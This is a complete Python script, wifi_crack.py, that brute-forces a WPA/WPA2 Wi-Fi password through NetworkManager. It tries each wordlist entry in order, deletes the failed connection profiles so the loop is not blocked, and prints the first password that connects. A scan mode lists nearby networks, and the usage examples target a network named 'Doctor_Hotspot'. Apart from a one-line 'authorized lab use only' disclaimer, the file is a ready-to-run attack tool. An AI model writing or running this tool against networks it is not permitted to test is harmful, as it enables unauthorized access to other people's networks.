#!/usr/bin/env python3
"""
wifi_crack.py  —  automatic online dictionary attack on a WPA/WPA2 network.

It tries every password in a wordlist, in order (line 1 first), by actually
asking NetworkManager (`nmcli`) to connect to the chosen network. It stops the
instant one password connects and prints it.

Why a naive loop "does nothing": a failed `nmcli dev wifi connect` leaves a
saved connection profile behind, which blocks/!poisons the next attempt. This
tool DELETES that stale profile after every failed try, so the loop really
walks the whole list.

Authorized lab use only — run it against a network you own or are permitted to
test.

Examples
--------
  # list nearby networks first:
  python3 wifi_crack.py --scan

  # attack a network with the project wordlist (tries ALL lines, in order):
  python3 wifi_crack.py "Doctor_Hotspot"

  # tune it: custom list, 10 s per attempt, start at line 20, skip <8-char
  # entries (they can never be a valid WPA2 key):
  python3 wifi_crack.py "Doctor_Hotspot" -w ../wordlist.txt -t 10 --start 20 --wifi-min
"""
import argparse
import os
import re
import subprocess
import sys
import time

_HERE = os.path.dirname(os.path.abspath(__file__))
_ROOT = os.path.dirname(_HERE)
DEFAULT_WORDLIST = next((p for p in (os.path.join(_ROOT, "wordlist.txt"),
                                     os.path.join(_HERE, "wordlist.txt"))
                         if os.path.exists(p)), os.path.join(_ROOT, "wordlist.txt"))


# ---------------------------------------------------------------------------
def _nmcli(args, timeout):
    return subprocess.run(["nmcli", *args], capture_output=True, text=True, timeout=timeout)


def scan_networks():
    """Return [{'ssid','signal','security'}] of nearby networks."""
    try:
        out = _nmcli(["-t", "-f", "SSID,SIGNAL,SECURITY", "dev", "wifi", "list",
                      "--rescan", "auto"], 25).stdout
    except Exception as exc:  # noqa: BLE001
        print(f"scan failed: {exc}", file=sys.stderr)
        return []
    nets, seen = [], set()
    for line in out.splitlines():
        parts = [p.replace("\\:", ":") for p in re.split(r"(?<!\\):", line)]
        if len(parts) < 3 or not parts[0]:
            continue
        ssid = parts[0]
        if ssid in seen:
            continue
        seen.add(ssid)
        nets.append({"ssid": ssid, "signal": parts[1], "security": parts[2]})
    return nets


def delete_profiles(ssid):
    """Remove any saved connection profile(s) for this SSID (and 'SSID 1' dupes)."""
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "NAME", "connection", "show"],
                             capture_output=True, text=True, timeout=10).stdout
        for name in out.splitlines():
            name = name.strip()
            if name == ssid or name.startswith(ssid + " "):
                subprocess.run(["nmcli", "connection", "delete", name],
                               capture_output=True, text=True, timeout=10)
    except Exception:
        pass


def connected_to(ssid):
    """True if we are currently associated to `ssid`."""
    try:
        out = subprocess.run(["nmcli", "-t", "-f", "ACTIVE,SSID", "dev", "wifi"],
                             capture_output=True, text=True, timeout=10).stdout
        for line in out.splitlines():
            parts = [p.replace("\\:", ":") for p in re.split(r"(?<!\\):", line)]
            if len(parts) >= 2 and parts[0] == "yes" and parts[1] == ssid:
                return True
    except Exception:
        pass
    return False


def try_password(ssid, pw, wait=12):
    """One real attempt. Cleans the stale profile first AND after a failure.
    Returns (connected: bool, message: str)."""
    delete_profiles(ssid)
    try:
        p = _nmcli(["-w", str(wait), "dev", "wifi", "connect", ssid, "password", pw], wait + 5)
        out = ((p.stdout or "") + (p.stderr or "")).strip()
        ok = p.returncode == 0 and ("successfully activated" in out.lower()
                                    or connected_to(ssid))
    except subprocess.TimeoutExpired:
        ok, out = False, "timed out"
    except FileNotFoundError:
        raise RuntimeError("nmcli not found — this tool needs NetworkManager (Linux).")
    if not ok:
        delete_profiles(ssid)          # don't let a wrong try block the next one
    return ok, (out.splitlines()[-1] if out else f"(exit; connected={ok})")


def load_words(path):
    with open(path, encoding="utf-8", errors="replace") as f:
        return [ln.strip() for ln in f if ln.strip()]


def crack(ssid, words, wait=12, start=1, wifi_min=False,
          on_attempt=None, connect=try_password):
    """Try each password in order until one connects. Returns the password or None.
    `on_attempt(index, pw, ok_or_None, message)` is called for every line
    (ok_or_None is None when the line was skipped)."""
    for i, pw in enumerate(words, 1):
        if i < start:
            continue
        if wifi_min and len(pw) < 8:
            if on_attempt:
                on_attempt(i, pw, None, "skipped (<8 chars — invalid WPA2 key)")
            continue
        ok, msg = connect(ssid, pw, wait)
        if on_attempt:
            on_attempt(i, pw, ok, msg)
        if ok:
            return pw
    return None


# ---------------------------------------------------------------------------
def main(argv=None):
    ap = argparse.ArgumentParser(description="Automatic online WPA/WPA2 dictionary attack (nmcli).")
    ap.add_argument("ssid", nargs="?", help="target network name")
    ap.add_argument("-w", "--wordlist", default=DEFAULT_WORDLIST, help="password list (one per line)")
    ap.add_argument("-t", "--wait", type=int, default=12, help="seconds to wait per attempt")
    ap.add_argument("--start", type=int, default=1, help="start at this line number")
    ap.add_argument("--max", type=int, default=0, help="try at most this many (0 = all)")
    ap.add_argument("--wifi-min", action="store_true",
                    help="skip passwords shorter than 8 chars (can't be a WPA2 key)")
    ap.add_argument("--scan", action="store_true", help="list nearby networks and exit")
    args = ap.parse_args(argv)

    if args.scan:
        nets = scan_networks()
        if not nets:
            print("no networks found (is Wi-Fi on?)"); return 1
        print(f"{'SSID':32} {'SIGNAL':>6}  SECURITY")
        for n in nets:
            print(f"{n['ssid']:32} {n['signal']:>6}  {n['security']}")
        return 0

    if not args.ssid:
        ap.error("give a target SSID (or use --scan to list them)")

    words = load_words(args.wordlist)
    if args.max > 0:
        words = words[:args.start - 1 + args.max]
    total = len(words)
    print(f"[*] target   : {args.ssid}")
    print(f"[*] wordlist : {args.wordlist}  ({total} passwords)")
    print(f"[*] trying every password in order until one connects "
          f"(~{args.wait}s max per attempt)…\n")

    t0 = time.time()

    def report(i, pw, ok, msg):
        if ok is None:
            print(f"  [{i:>4}/{total}]  --  {pw!r:20}  {msg}")
        else:
            mark = "✅ CONNECTED" if ok else "✗"
            print(f"  [{i:>4}/{total}]  {mark:12} {pw!r:20}  {msg}")

    try:
        found = crack(args.ssid, words, wait=args.wait, start=args.start,
                      wifi_min=args.wifi_min, on_attempt=report)
    except KeyboardInterrupt:
        print("\n[!] stopped by user."); return 130
    except RuntimeError as exc:
        print(f"\n[!] {exc}"); return 2

    dt = time.time() - t0
    print()
    if found:
        print(f"[+] SUCCESS — password is: {found!r}")
        print(f"[+] connected to {args.ssid!r} in {dt:.0f}s. You are now on the network.")
        return 0
    print(f"[-] exhausted the list in {dt:.0f}s — no password connected.")
    print("[-] add better guesses to the TOP of the wordlist, or the key is too "
          "strong for a dictionary attack (the defensive lesson).")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
